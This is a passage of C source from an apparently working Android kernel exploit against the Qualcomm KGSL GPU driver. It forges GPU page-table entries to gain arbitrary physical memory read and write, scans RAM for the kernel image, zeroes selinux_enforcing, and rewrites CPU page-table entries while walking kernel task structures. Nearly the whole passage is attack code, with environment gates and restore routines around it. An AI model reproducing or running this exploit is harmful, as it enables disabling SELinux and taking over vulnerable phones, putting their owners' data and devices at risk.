        void *dp = svmmap(dg.id, 0x1000, (void *)0x10000000UL, 1);
        if (dp != MAP_FAILED) munmap(dp, 0x1000);
        struct kgsl_gpuobj_free df = { .id = dg.id };
        ioctl(fd, IOCTL_GPUOBJ_FREE, &df);
    }
}
static uint64_t g_ram_base, g_ram_end;
static uint64_t g_base_phys;
static unsigned g_base_score;
static int g_base_valid;

// Take a fresh free L3 entry. Its original value is saved for restoration.
// Reading it back through the alias is always safe (proven stage-1 primitive).
static int s3_take_idx(void) {
    while (s3_idx_next <= S3_IDX_LAST) {
        int i = s3_idx_next++;
        if (s3_idx_used[i]) continue;
        if (s2_alias_read64(h_l3.a, (uint64_t)i * 8, &s3_idx_saved[i])) return -1;
        s3_idx_used[i] = 1;
        s3_idx_ever[i] = 1;
        s3_used_count++;
        return i;
    }
    // Recycle a previously-forged (now released) entry. The whole-ASID flush
    // forces the GPU to re-walk it with the new PA; without this the scan would
    // be limited to ~494 pages (2 MB) and could never reach the banner region.
    for (int i = S3_IDX_FIRST; i <= S3_IDX_LAST; i++) {
        if (!s3_idx_ever[i] || s3_idx_used[i]) continue;
        s3_flush_tlb();
        s3_idx_used[i] = 1;
        s3_used_count++;
        return i;
    }
    return -1;
}

// Restore one entry, verified. Called after each scan/header read so no forged
// entry is left live while the next page is probed.
static int s3_release_idx(int idx) {
    if (idx < 0 || !s3_idx_used[idx]) return 0;
    if (s2_alias_write64_verified(h_l3.a, (uint64_t)idx * 8, s3_idx_saved[idx])) return -1;
    s3_idx_used[idx] = 0;            // free for recycling (s3_idx_ever stays set)
    return 0;
}

// Restore every entry we ever forged (safety net) and flush the whole ASID via
// a dummy map/unmap outside the spray (design 3.5). Done before every park.
static int s3_restore_all(void) {
    int bad = 0;
    for (int i = 0; i < 512; i++)
        if (s3_idx_used[i] && s3_release_idx(i)) bad = 1;
    {
        struct kgsl_gpuobj_alloc dg = { .size = 0x1000, .flags = USE_CPU_MAP, .va_len = 0x1000 };
        if (!ioctl(fd, IOCTL_GPUOBJ_ALLOC, &dg)) {
            void *dp = svmmap(dg.id, 0x1000, (void *)0x10000000UL, 1);
            if (dp != MAP_FAILED) munmap(dp, 0x1000);
            struct kgsl_gpuobj_free df = { .id = dg.id };
            ioctl(fd, IOCTL_GPUOBJ_FREE, &df);
        }
    }
    printf("[W] restored %d forged PTEs\n", s3_used_count);
    return bad ? -1 : 0;
}

// Batch-read n bytes (multiple of 8, <= 128) from a forged VA into dst. Uses
// the same 8-byte CP_MEM_TO_MEM encoding proven by gpu_read8(), just batched.
static int s3_gpu_read(uint64_t va, void *dst, size_t n) {
    unsigned chunks = (unsigned)((n + 7) / 8);
    if (!chunks || chunks > 16) return -1;
    mark[0] = 0xdeadbeef;
    uint32_t *p = cmd; memset(cmd, 0, 0x1000);
    for (unsigned i = 0; i < chunks; i++) {
        *p++ = t7(CP_MEM_TO_MEM, 5); *p++ = 0x20000004u;
        p = put_addr(p, scg + (uint64_t)i * 8u);   // dst = scratch slot i
        p = put_addr(p, va + (uint64_t)i * 8u);    // src = forged VA
    }
    uint32_t mv = m2();
    *p++ = t7(CP_MEM_WRITE, 3); p = put_addr(p, mgpu); *p++ = mv;
    if (submit((unsigned)(p - cmd), mv)) return -1;
    cache_inval(scratch, 0x1000);
    memcpy(dst, scratch, n);
    return 0;
}

// Physical WRITE of 8 bytes: scratch (CPU-filled, cleaned) -> forged VA.
// The read direction is gpu_read8(); here dst/src are simply swapped.
static int s3_gpu_write8(uint64_t va, uint64_t val) {
    scratch[0] = (uint32_t)val;
    scratch[1] = (uint32_t)(val >> 32);
    cache_clean(scratch, 8);
    mark[0] = 0xdeadbeef;
    uint32_t *p = cmd; memset(cmd, 0, 0x1000);
    *p++ = t7(CP_MEM_TO_MEM, 5); *p++ = 0x20000004u;
    p = put_addr(p, va);                          // dst = forged VA
    p = put_addr(p, scg);                         // src = scratch
    uint32_t mv = m2();
    *p++ = t7(CP_MEM_WRITE, 3); p = put_addr(p, mgpu); *p++ = mv;
    return submit((unsigned)(p - cmd), mv);
}

// Forge a leaf for pa at a fresh free entry. Every PTE write is readback
// verified (design hard-stop rule 4). Returns the entry index and its VA.
static int s3_forge(uint64_t tmpl, uint64_t pa, int *idx_out, uint64_t *va_out) {
    int idx = s3_take_idx();
    if (idx < 0) return -1;
    uint64_t pte = s2_forge_leaf(tmpl, pa & PA_MASK);
    if (s2_alias_write64_verified(h_l3.a, (uint64_t)idx * 8, pte)) return -1;
    *idx_out = idx;
    *va_out = SPRAY_VA(h_l3.w, h_l3.j) + (uint64_t)idx * 0x1000ULL;
    return 0;
}

// 1. Self-test on the MAG0 data page of the proven L3 (a page we already own).
static int s3_selftest(void) {
    uint64_t pa = h_l3.tmpl0 & PA_MASK;
    int idx; uint64_t va;
    if (s3_forge(h_l3.tmpl0, pa, &idx, &va)) {
        printf("[!] SELFTEST forge/verify failed\n"); return -1;
    }
    uint64_t orig = 0, pat, gpu_rb = 0, cpu_rb = 0, restored = 0;
    if (s3_gpu_read(va, &orig, 8)) { printf("[!] SELFTEST initial read failed\n"); return -1; }
    pat = 0xc0ffee5a00000000ULL | ((uint64_t)getpid() << 16) | (uint64_t)(m2() & 0xffff);
    if (pat == orig) pat ^= 0x55aa55aau;
    if (s3_gpu_write8(va, pat)) { printf("[!] SELFTEST write failed\n"); return -1; }
    // Readback through the SAME forged VA (design step 1).
    if (s3_gpu_read(va, &gpu_rb, 8)) { printf("[!] SELFTEST GPU readback failed\n"); return -1; }
    // Readback through the CPU mapping of the same physical page (cache_inval).
    volatile uint64_t *cp = (volatile uint64_t *)spray_cpu[h_l3.w][h_l3.j];
    if (!getenv("S3_NOINVAL")) cache_inval((void *)cp, 0x40);
    cpu_rb = *cp;
    // ALWAYS restore the original 8 bytes, even if a comparison failed.
    if (s3_gpu_write8(va, orig)) { printf("[!] SELFTEST restore write failed\n"); return -1; }
    if (s3_gpu_read(va, &restored, 8)) { printf("[!] SELFTEST restore readback failed\n"); return -1; }
    cache_inval((void *)cp, 0x40);
    int ok = (gpu_rb == pat) && (cpu_rb == pat) && (restored == orig);
    printf("[W] SELFTEST %s idx=%d pa=0x%llx pat=%016llx gpu=%016llx cpu=%016llx orig=%016llx restore=%016llx expect=%08x\n",
           ok ? "OK" : "FAIL", idx, (unsigned long long)pa,
           (unsigned long long)pat, (unsigned long long)gpu_rb,
           (unsigned long long)cpu_rb, (unsigned long long)orig,
           (unsigned long long)restored, MAG0(h_l3.w, h_l3.j));
    if (s3_release_idx(idx)) return -1;
    return ok ? 0 : -1;
}

// ARMd header score from kernel_base_refine.md section 1.4 (score >= 9 = hit).
static unsigned s3_check_header(const unsigned char *h, uint64_t pa, uint64_t ram_end) {
    uint32_t code0, code1, magic;
    uint64_t text_off, img_size, flags, r0, r1, r2;
    memcpy(&code0, h, 4); memcpy(&code1, h + 4, 4);
    memcpy(&text_off, h + 8, 8); memcpy(&img_size, h + 16, 8);
    memcpy(&flags, h + 24, 8);
    memcpy(&magic, h + 0x38, 4);
    if (magic != 0x644d5241u) return 0;             // "ARMd" LE
    if ((code0 >> 26) != 0x05u) return 0;           // must be an A64 B
    unsigned score = 4;
    uint32_t imm26 = code0 & 0x03ffffffu;
    int32_t imm = (int32_t)imm26;                   // sign-extend 26 bits
    if (imm & (1 << 25)) imm -= (1 << 26);
    int64_t target = (int64_t)imm * 4;
    if (target > 0 && (uint64_t)target < img_size) score += 2;
    if (text_off == 0x80000ULL) score += 2;
    if ((flags & 1ULL) == 0) score += 1;            // little endian
    if (((flags >> 1) & 3ULL) == 1) score += 1;     // 4 KiB pages
    if ((flags >> 3) & 1ULL) score += 1;            // place anywhere
    memcpy(&r0, h + 32, 8); memcpy(&r1, h + 40, 8); memcpy(&r2, h + 48, 8);
    if (r0 == 0 && r1 == 0 && r2 == 0) score += 1;
    if (img_size >= 0x01000000ULL && img_size <= 0x08000000ULL &&
        pa + img_size <= ram_end) score += 1;
    if (code1 == 0) score += 1;
    return score;
}

// Search +/-64 KiB around base_est in 4 KiB steps for a score>=9 header.
static unsigned s3_validate_base(uint64_t base_est, uint64_t ram_end, uint64_t *base_out) {
    unsigned best = 0;
    uint64_t lo = (base_est > S3_HDR_SPAN) ? base_est - S3_HDR_SPAN : 0;
    uint64_t hi = base_est + S3_HDR_SPAN;
    for (uint64_t c = (lo & ~0xfffull); c <= hi; c += 0x1000ULL) {
        int idx; uint64_t va;
        if (s3_forge((c & 1) ? h_l3.tmpl1 : h_l3.tmpl0, c, &idx, &va)) return 0;
        unsigned char hdr[64];
        int fail = s3_gpu_read(va, hdr, sizeof hdr);
        int rel = s3_release_idx(idx);
        if (fail || rel) return 0;                  // fault/timeout: stop
        unsigned sc = s3_check_header(hdr, c, ram_end);
        if (sc >= 9) { *base_out = c; return sc; }
        if (sc > best) best = sc;
    }
    return best;
}

// 2. Bounded physical RAM scan for the banner, then ARMd header validation.
static int s3_scan_ram(int scanmax) {
    // Verified on-device (/proc/version): "Linux version 4.9.193-perf+ (lgmobile@...)".
    // The old needle had a space instead of '+' after "perf" and never matched.
    static const char needle[] = "Linux version 4.9.193-perf+ (";
    const size_t nlen = sizeof(needle) - 1;
    static const uint64_t Svals[2] = { 0x158000FULL, 0x1880030ULL };
    static const char prefix[] = "Linux version ";

    // Entries are now recycled with a TLB flush, so the scan is bounded only
    // by scanmax (and the RAM range). Keep a small absolute ceiling so a bad
    // argument cannot hang the device.
    if (scanmax > 32768) scanmax = 32768;
    printf("[W] scan max=%d pages\n", scanmax);

    for (int n = 0; n < scanmax; n++) {
        uint64_t pa = g_ram_base + (uint64_t)n * 0x1000ULL;
        if (g_ram_end < pa || pa + 0x1000ULL > g_ram_end) {
            if (n == 0) printf("[!] RAM window empty (base=0x%llx end=0x%llx)\n",
                               (unsigned long long)g_ram_base, (unsigned long long)g_ram_end);
            scanmax = n;    // report the real number scanned
            break;
        }
        int idx; uint64_t va;
        if (s3_forge((n & 1) ? h_l3.tmpl1 : h_l3.tmpl0, pa, &idx, &va)) {
            printf("[!] scan forge failed at pa=0x%llx\n", (unsigned long long)pa);
            return -1;
        }
        // First 16 bytes are the primary probe; one extra 16-byte chunk covers
        // the known banner at image offset 0x...000F (page offset 15).
        unsigned char buf[32];
        int fail = s3_gpu_read(va, buf, sizeof buf);
        int pre = -1;
        if (!fail)
            for (int k = 0; k + 14 <= (int)sizeof buf; k++)
                if (!memcmp(buf + k, prefix, 14)) { pre = k; break; }
        if (pre < 0) {
            if (fail || s3_release_idx(idx)) return -1;
            continue;
        }
        // Prefix hit: read enough bytes to validate the full 28-byte needle.
        unsigned char ext[96];
        fail = s3_gpu_read(va, ext, sizeof ext);
        int off = -1;
        if (!fail)
            for (int k = 0; k + (int)nlen <= (int)sizeof ext; k++)
                if (!memcmp(ext + k, needle, nlen)) { off = k; break; }
        if (fail || s3_release_idx(idx)) return -1;
        if (off < 0) continue;

        uint64_t hit = pa + (uint64_t)off;
        int validated = 0;
        for (int s = 0; s < 2 && !validated; s++) {
            if (hit < Svals[s]) continue;
            uint64_t base = 0;
            unsigned sc = s3_validate_base(hit - Svals[s], g_ram_end, &base);
            if (sc >= 9) {
                g_base_phys = base; g_base_score = sc; g_base_valid = 1;
                // Print both [W] lines only once the header is validated.
                printf("[W] banner=0x%llx\n", (unsigned long long)hit);
                printf("[W] KERNEL BASE PHYS=0x%llx score=%u\n",
                       (unsigned long long)base, sc);
                validated = 1;
            }
        }
        if (validated) return 0;              // base found: stop scanning
        printf("[!] banner at 0x%llx but no score>=9 ARMd header nearby\n",
               (unsigned long long)hit);
    }
    printf("[W] scan done (%d pages), no validated kernel base\n", scanmax);
    return 0;
}

// Diagnostic: find the real selinux_enforcing in a window around the computed
// address. In 4.9 the globals are selinux_enforcing (int, 1) followed 8 bytes
// later by ss_initialized (int, 1), so two consecutive u64==1 words are a
// strong signature. Reads only; prints candidates for a follow-up write.
static void s3_find_selinux(void) {
    if (!g_base_valid) { printf("[!] FINDSEL needs a validated base\n"); return; }
    uint64_t center = g_base_phys + S3_SELINUX_OFF;
    uint64_t lo = center > 0x20000ULL ? center - 0x20000ULL : 0;
    int found = 0;
    printf("[W] FINDSEL scanning 0x%llx..0x%llx\n",
           (unsigned long long)lo, (unsigned long long)(center + 0x20000ULL));
    {
        uint64_t cp = center & ~0xfffull;
        uint64_t off = (center & 0xfffull) & ~7ull;
        int ci; uint64_t cva;
        if (!s3_forge(h_l3.tmpl0, cp, &ci, &cva)) {
            unsigned char cb[64];
            if (!s3_gpu_read(cva + off, cb, sizeof cb)) {
                printf("[W] FINDSEL center words: ");
                for (int i = 0; i < 64; i += 4)
                    printf("%08x ", *(uint32_t *)(void *)(cb + i));
                printf("\n");
            }
            s3_release_idx(ci);
        }
    }
    for (uint64_t pg = (lo & ~0xfffull); pg <= center + 0x20000ULL; pg += 0x1000ULL) {
        int idx; uint64_t va;
        if (s3_forge(h_l3.tmpl0, pg, &idx, &va)) return;
        unsigned char buf[128];
        int fail = 0;
        for (int o = 0; o < 4096 && !fail; o += 128)
            fail = s3_gpu_read(va + (uint64_t)o, buf, sizeof buf);
        if (s3_release_idx(idx)) return;
        if (fail) return;
        // Re-read each 128-byte chunk and look for two adjacent u64==1 words.
        for (int o = 0; o < 4096; o += 128) {
            if (s3_gpu_read(va + (uint64_t)o, buf, sizeof buf)) return;
            // selinux_enforcing is an int (4 bytes); ss_initialized is 8 bytes
            // after it. Match v[k]==1 && v[k+2]==1 with v in u32 units.
            uint32_t *v = (uint32_t *)buf;
            for (int k = 0; k < 30; k++) {
                if (v[k] == 1 && v[k + 2] == 1 && found < 32) {
                    found++;
                    uint64_t a = pg + (uint64_t)o + (uint64_t)k * 4;
                    printf("[W] FINDSEL cand=%d phys=0x%llx (center%+lld)\n",
                           found, (unsigned long long)a,
                           (long long)((a > center) ? (long long)(a - center)
                                                    : -(long long)(center - a)));
                }
            }
        }
    }
    printf("[W] FINDSEL done: %d candidates\n", found);
}

// 3. Optional selinux_enforcing write (off unless S3_WRITE=1). Hard stop when
// the base was not validated. Read-modify-write 8 bytes, zeroing only the low
// u32; read back through the same forged VA. No cred/modprobe/execve.
static int s3_selinux_write(void) {
    if (!g_base_valid) {
        printf("[!] S3_WRITE requested but kernel base NOT validated; hard stop\n");
        return -1;
    }
    uint64_t pa = g_base_phys + S3_SELINUX_OFF;
    if (getenv("S3_CANDPHYS")) pa = strtoull(getenv("S3_CANDPHYS"), NULL, 0);
    printf("[W] selinux target phys=0x%llx (computed=0x%llx)\n",
           (unsigned long long)pa, (unsigned long long)(g_base_phys + S3_SELINUX_OFF));
    if (pa < g_ram_base || pa + 8ULL > g_ram_end) {
        printf("[!] selinux PA 0x%llx outside scan RAM range; hard stop\n",
               (unsigned long long)pa);
        return -1;
    }
    int idx; uint64_t va;
    if (s3_forge(h_l3.tmpl0, pa & ~0xfffull, &idx, &va)) {
        printf("[!] selinux forge/verify failed\n"); return -1;
    }
    uint64_t target = va + (pa & 0xfffULL);
    uint64_t orig8 = 0, rb8 = 0;
    int fail = s3_gpu_read(target, &orig8, 8);
    if (!fail) {
        uint32_t orig32 = (uint32_t)orig8;
        if (orig32 > 1) {
            printf("[!] selinux value %u is not 0/1; hard stop before write\n", orig32);
            fail = 1;
        }
        uint64_t new8 = orig8 & 0xffffffff00000000ULL;   // low u32 := 0
        if (!fail && s3_gpu_write8(target, new8)) fail = 1;
        if (!fail && s3_gpu_read(target, &rb8, 8)) fail = 1;
        if (!fail)
            printf("[W] SELINUX WRITE phys=0x%llx readback=%u orig=%u\n",
                   (unsigned long long)pa, (uint32_t)rb8, orig32);
        // Experiment: evict any stale (clean) CPU cache line holding the old
        // value, so the next kernel read comes from DDR. Distinguishes "CPU
        // cache stale" from "GPU write never reached DDR (GPU L2 write-back)".
        if (!fail && getenv("S3_SWEEP") && g_press && g_press_off > 0x1000) {
            volatile char *q = (volatile char *)g_press;
            size_t nn = g_press_off; if (nn > (96UL << 20)) nn = 96UL << 20;
            for (size_t i = 0; i < nn; i += 64) (void)q[i];
            __asm volatile("dsb sy" ::: "memory");
            printf("[W] cache sweep done (%zu MB)\n", nn >> 20);
        }
    }
    if (fail) printf("[!] selinux read/write/readback failed\n");
    if (s3_release_idx(idx)) return -1;
    return fail ? -1 : 0;
}

static void run_stage3(void) {
    printf("[W] STAGE3: physical write selftest + kernel-base scan (dormant by default)\n");
    s2_prove_owners();
    if (!have_l3) {
        printf("[!] stage3 requires a proven L3; stopping without forging\n");
        park_forever("stage3: no proven L3");
    }

    g_ram_base = 0x80000000ULL;
    g_ram_end  = 0x100000000ULL;
    if (getenv("S3_RAM_BASE")) g_ram_base = strtoull(getenv("S3_RAM_BASE"), NULL, 0);
    if (getenv("S3_RAM_END"))  g_ram_end  = strtoull(getenv("S3_RAM_END"), NULL, 0);
    int scanmax = getenv("S3_SCANMAX") ? atoi(getenv("S3_SCANMAX")) : 8192;
    if (scanmax < 0) scanmax = 0;
    printf("[W] scan RAM=[0x%llx,0x%llx) max=%d L3 alias=%d w=%d j=%d\n",
           (unsigned long long)g_ram_base, (unsigned long long)g_ram_end,
           scanmax, h_l3.a, h_l3.w, h_l3.j);

    // 1. WRITE self-test on a physical page we already know is ours.
    if (s3_selftest()) {
        printf("[!] stage3 self-test failed; stopping\n");
        s3_restore_all();
        park_forever("stage3: self-test failed");
    }

    // 2. Capped banner + ARMd scan. Stop on the first fault/timeout.
    if (s3_scan_ram(scanmax)) {
        s3_restore_all();
        park_forever("stage3: scan fault/timeout");
    }

    // 2b. Optional diagnostic: locate the real selinux_enforcing/globals.
    if (getenv("S3_FINDSEL")) s3_find_selinux();

    // 3. Optional kernel-data write; hard stop earlier if base not validated.
    if (getenv("S3_WRITE")) {
        if (s3_selinux_write()) {
            s3_restore_all();
            park_forever("stage3: selinux write stopped");
        }
    } else {
        printf("[W] S3_WRITE unset; no kernel data written\n");
    }

    s3_restore_all();
    park_forever("stage3 complete");
}

// ===========================================================================
// STAGE4 (env-gated STAGE4=1): CPU-visible alias without the CPU-PTE lottery.
//
// The SMMU primitive gives arbitrary physical R/W, but GPU writes to kernel
// data are not CPU-visible (kernel data is cacheable). CPU page-table walks,
// however, were shown coherent with GPU-written PTEs in an earlier experiment.
// So instead of winning the CPU-PTE reclaim lottery, we FIND the CPU PTE that
// already maps our own spray VA WVA -> MAG0 page (content scan through the
// SMMU window), rewrite that PTE with the SMMU primitive to point at the
// target page, force the CPU to re-walk it (mprotect), and patch the target
// through the resulting CPU mapping. The PTE is restored afterwards.
//
// Every step is readback-verified through the SMMU window; on any mismatch the
// run stops and restores.
//
// Env: S4_PTE_BASE / S4_PTE_END  physical scan range (default 0x80000000/0x180000000)
//      S4_TARGET_PHYS           physical address to patch (default 0x82900ef0 = selinux_enforcing)
// ===========================================================================
#define S4_MAX 400

static sigjmp_buf s4_jmp;
static volatile sig_atomic_t s4_faulted;
static void s4_segv(int sig) { (void)sig; s4_faulted = 1; siglongjmp(s4_jmp, 1); }

// A CPU leaf PTE for a present, AF page pointing at pa.
static int s4_is_cpu_pte(uint64_t v, uint64_t pa) {
    if ((v & 3ULL) != 3ULL) return 0;
    if (!(v & AF_BIT)) return 0;
    if ((v & PA_MASK) != (pa & PA_MASK)) return 0;
    return 1;
}

// Write n forged leaf PTEs into the proven L3 in ONE submission.
static int s4_batch_forge(const int *idxs, int n, const uint64_t *pas) {
    mark[0] = 0xdeadbeef;
    uint32_t *p = cmd; memset(cmd, 0, 0x10000);
    for (int i = 0; i < n; i++) {
        uint64_t pte = s2_forge_leaf(h_l3.tmpl0, pas[i] & PA_MASK);
        uint64_t ga = ALIAS(h_l3.a) + (uint64_t)idxs[i] * 8ULL;
        *p++ = t7(CP_MEM_WRITE, 3); p = put_addr(p, ga);     *p++ = (uint32_t)pte;
        *p++ = t7(CP_MEM_WRITE, 3); p = put_addr(p, ga + 4); *p++ = (uint32_t)(pte >> 32);
    }
    uint32_t mv = m2();
    *p++ = t7(CP_MEM_WRITE, 3); p = put_addr(p, mgpu); *p++ = mv;
    return submit((unsigned)(p - cmd), mv);
}

// Read entries 0 and 1 of n forged VAs in ONE submission.
static int s4_batch_read2(const uint64_t *vas, int n, uint64_t *v0, uint64_t *v1) {
    mark[0] = 0xdeadbeef;
    uint32_t *p = cmd; memset(cmd, 0, 0x10000);
    for (int i = 0; i < n; i++) {
        for (int k = 0; k < 2; k++) {
            *p++ = t7(CP_MEM_TO_MEM, 5); *p++ = 0x20000004u;
            p = put_addr(p, scg + (uint64_t)(i * 2 + k) * 8u);
            p = put_addr(p, vas[i] + (uint64_t)k * 8u);
        }
    }
    uint32_t mv = m2();
    *p++ = t7(CP_MEM_WRITE, 3); p = put_addr(p, mgpu); *p++ = mv;
    if (submit((unsigned)(p - cmd), mv)) return -1;
    cache_inval(scratch, 0x1000 + (size_t)n * 64);
    for (int i = 0; i < n; i++) {
        v0[i] = (uint64_t)scratch[i * 4 + 0] | ((uint64_t)scratch[i * 4 + 1] << 32);
        v1[i] = (uint64_t)scratch[i * 4 + 2] | ((uint64_t)scratch[i * 4 + 3] << 32);
    }
    return 0;
}

// Scan [lo,hi) in 4 KB steps for the page-table page whose entries 0/1 map
// pa0/pa1 (our 8 KB gpuobj pages at WVA). 1 = found (page phys in *pg_out),
// 0 = not found, -1 = error.
static int s4_find_pte(uint64_t lo, uint64_t hi, uint64_t pa0, uint64_t pa1, uint64_t *pg_out) {
    static int idxs[S4_MAX];
    static uint64_t vas[S4_MAX], v0[S4_MAX], v1[S4_MAX], pas[S4_MAX];
    int n = 0;
    for (; n < S4_MAX; n++) {
        idxs[n] = s3_take_idx();
        if (idxs[n] < 0) break;
        vas[n] = SPRAY_VA(h_l3.w, h_l3.j) + (uint64_t)idxs[n] * 0x1000ULL;
    }
    if (n < 2) { printf("[F] only %d L3 entries available\n", n); return -1; }
    printf("[F] scan batch=%d entries per flush\n", n);
    if (hi <= lo) { printf("[F] empty scan range\n"); return 0; }
    uint64_t pages = (hi - lo) >> 12, done = 0;
    unsigned passes = 0;
    while (done < pages) {
        int m = 0;
        for (; m < n && done < pages; m++, done++) pas[m] = lo + (done << 12);
        if ((passes & 3) == 0)
            printf("[F] pass %u at page %llu (0x%llx)\n", passes,
                   (unsigned long long)done, (unsigned long long)(lo + (done << 12)));
        passes++;
        if (s4_batch_forge(idxs, m, pas)) return -1;
        s3_flush_tlb();
        if (s4_batch_read2(vas, m, v0, v1)) return -1;
        for (int i = 0; i < m; i++) {
            // Exclude our own L3 page (its entries are e0 at 0 and e1 at 1).
            if (v0[i] == h_l3.tmpl0 && v1[i] == h_l3.e1) continue;
            if (s4_is_cpu_pte(v0[i], pa0) && s4_is_cpu_pte(v1[i], pa1)) {
                *pg_out = pas[i];
                printf("[F] FINDPTE page=0x%llx pte0=%016llx pte1=%016llx\n",
                       (unsigned long long)pas[i], (unsigned long long)v0[i],
                       (unsigned long long)v1[i]);
                return 1;
            }
        }
        if ((done & 0xfff) == 0)
            printf("[F] scanned %llu pages (0x%llx)\n", (unsigned long long)done,
                   (unsigned long long)(lo + (done << 12)));
    }
    return 0;
}

// Sweep the CPU caches with a dedicated buffer (NOT the pressure buffer: that
// is released before the scan, which made the old sweep a no-op) so any stale
// page-table line is written back and evicted before we rewrite the PTE
// through the SMMU.
static void s4_cache_sweep(void) {
    static char *buf;
    static const size_t sz = 16UL << 20;
    if (!buf) {
        buf = mmap(NULL, sz, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS|MAP_NORESERVE, -1, 0);
        if (buf == MAP_FAILED) { buf = NULL; return; }
    }
    for (size_t i = 0; i < sz; i += 64) buf[i] = (char)(i >> 6);
    __asm volatile("dsb sy" ::: "memory");
}

// Force the CPU to drop its TLB entry for wva by changing protections back and
// forth (the walk preserves the PA field).
static int s4_tlb_flush_va(void *wva) {
    if (mprotect(wva, 0x1000, PROT_READ)) return -1;
    if (mprotect(wva, 0x1000, PROT_READ | PROT_WRITE)) return -1;
    return 0;
}

static uint64_t s4_pte_page;    // physical page holding the CPU PTE of WVA page 0

// Rewrite the CPU PTE of WVA page 0 to map new_pa (attribute bits forced to
// Normal-WB inner-shareable user RW). Readback-verified through the SMMU.
static int s4_set_cpu_pte(uint64_t new_pa, uint64_t *written_out) {
    int idx; uint64_t va;
    if (s3_forge(h_l3.tmpl0, s4_pte_page, &idx, &va)) return -1;
    uint64_t cur = 0;
    if (s3_gpu_read(va, &cur, 8)) { s3_release_idx(idx); return -1; }
    uint64_t np = (cur & ~PA_MASK) | (new_pa & PA_MASK);
    // CPU stage-1 memory attributes (arch/arm64/include/asm/memory.h):
    //   MAIR idx 1 = MT_DEVICE_nGnRE, idx 4 = MT_NORMAL (cacheable WB).
    // AttrIndx must be 4 for a coherent Normal mapping.
    np &= ~(7ULL << 2); np |= (4ULL << 2);    // AttrIndx 4 = MT_NORMAL
    np |= (3ULL << 8);                        // inner shareable
    np |= PTE_AP1_USER; np &= ~PTE_AP2_RO;    // user, RW
    np |= AF_BIT | (1ULL << 11);              // AF, nG
    np |= (1ULL << 54) | (1ULL << 53);        // UXN | PXN
    // With CONFIG_ARM64_HW_AFDBM, PTE_WRITE == PTE_DBM: DBM must be SET or the
    // hardware treats the page as read-only.
    np |= (1ULL << 51);                      // DBM = 1 (writable)
    if (s3_gpu_write8(va, np)) { s3_release_idx(idx); return -1; }
    uint64_t rb = 0;
    int bad = s3_gpu_read(va, &rb, 8) || rb != np;
    s3_release_idx(idx);
    if (bad) { printf("[!] CPU PTE write/readback mismatch rb=%016llx want=%016llx\n",
                     (unsigned long long)rb, (unsigned long long)np); return -1; }
    if (written_out) *written_out = np;
    return 0;
}

// Read back the CPU PTE through the SMMU and compare with expect.
static int s4_verify_cpu_pte(uint64_t expect) {
    int idx; uint64_t va;
    if (s3_forge(h_l3.tmpl0, s4_pte_page, &idx, &va)) return -1;
    uint64_t rb = 0;
    int r = s3_gpu_read(va, &rb, 8);
    s3_release_idx(idx);
    if (r) return -1;
    if (rb != expect) {
        printf("[!] CPU PTE verify mismatch rb=%016llx want=%016llx (stale cache walk?)\n",
               (unsigned long long)rb, (unsigned long long)expect);
        return -1;
    }
    return 0;
}

// ===========================================================================
// STAGE4 directed lookup (S4_WALK=1): find our CPU PTE page by walking kernel
// structures instead of blind-scanning physical RAM (the blind scan can hit
// reserved holes and panic the device).
//
//   init_task (known symbol) -> tasks list -> our task_struct (by comm)
//     -> mm -> pgd -> pgd/pud/pmd/pte -> the PTE page of WVA
//
// Every step is validated against the known spray pages (pa0/pa1): a wrong
// struct offset simply fails the check and is never trusted.
// ===========================================================================
#define K_PAGE_OFFSET     0xffffff8000000000ULL
#define S4_INIT_TASK_OFF  0x2621f80ULL   // init_task - Image base, VERIFIED 2026-12-20

// Read n bytes of physical memory through a forged leaf. Forge ONCE per 4 KB
// page and read up to 128 bytes per GPU submission (s3_gpu_read's limit), then
// release the entry - this keeps the forge overhead 32x lower than per-chunk.
static int s4_pread(uint64_t pa, void *dst, size_t n) {
    uint8_t *d = (uint8_t *)dst;
    while (n) {
        uint64_t pg = pa & PA_MASK;
        size_t off = (size_t)(pa & 0xfffULL);
        size_t avail = 0x1000 - off;
        size_t want = (n < avail) ? n : avail;
        int idx; uint64_t va;
        if (s3_forge(h_l3.tmpl0, pg, &idx, &va)) return -1;
        int err = 0;
        for (size_t done = 0; done < want; ) {
            size_t chunk = want - done; if (chunk > 128) chunk = 128;
            if (s3_gpu_read(va + off + done, d + done, chunk)) { err = 1; break; }
            done += chunk;
        }
        s3_release_idx(idx);
        if (err) return -1;
        pa += want; d += want; n -= want;
    }
    return 0;
}
static int s4_pread64(uint64_t pa, uint64_t *v) { return s4_pread(pa, v, 8); }

static uint64_t g_init_task_pa, g_our_task_pa;
static int64_t g_kva_delta;   // S4_KVA_DELTA if PAGE_OFFSET differs from the assumption

static uint64_t s4_kva_to_pa(uint64_t kv) { return kv - K_PAGE_OFFSET + (uint64_t)g_kva_delta; }
static uint64_t s4_pa_to_kva(uint64_t pa) { return pa + K_PAGE_OFFSET - (uint64_t)g_kva_delta; }

static int s4_kptr_ok(uint64_t kv) {
    if ((kv & 0xffff000000000000ULL) != 0xffff000000000000ULL) return 0;
    uint64_t pa = s4_kva_to_pa(kv);
    return pa >= 0x80000000ULL && pa < 0x180000000ULL;
}

// Search the doubly linked list whose head is head_pa for our process.
// Walks backwards from the tail (most recently created tasks first).
static int s4_try_list(uint64_t head_pa, int tasks_off, int comm_off) {
    uint64_t prev = 0;
    if (s4_pread64(head_pa + 8, &prev)) return -1;
    if (!s4_kptr_ok(prev)) return -1;
    uint64_t cur = s4_kva_to_pa(prev);
    for (int i = 0; i < 800; i++) {
        if (cur == head_pa) return 0;
        if (cur < (uint64_t)tasks_off) return -1;
        uint64_t task_pa = cur - (uint64_t)tasks_off;
        uint64_t c = 0;
        if (s4_pread64(task_pa + (uint64_t)comm_off, &c)) return -1;
        char nm[9]; memcpy(nm, &c, 8); nm[8] = 0;
        if (!memcmp(nm, "kgsl_smm", 8)) {
            g_our_task_pa = task_pa;
            printf("[K] our task phys=0x%llx comm=%s list_off=0x%x\n",
                   (unsigned long long)task_pa, nm, tasks_off);
            return 1;
        }
        uint64_t pv = 0;
        if (s4_pread64(cur + 8, &pv)) return -1;
        if (!s4_kptr_ok(pv)) return -1;
        cur = s4_kva_to_pa(pv);
    }
    return 0;
}

// Follow one pgd candidate down to the PTE for WVA and check entries 0/1 map
// pa0/pa1. This kernel is 3-level (CONFIG_PGTABLE_LEVELS=3, VA_BITS=39,
// PGDIR_SHIFT=30), so the indices start at bit 30. 1 = ours, 0 = no, -1 = err.
static int s4_walk_check(uint64_t pgd_pa, uint64_t pa0, uint64_t pa1,
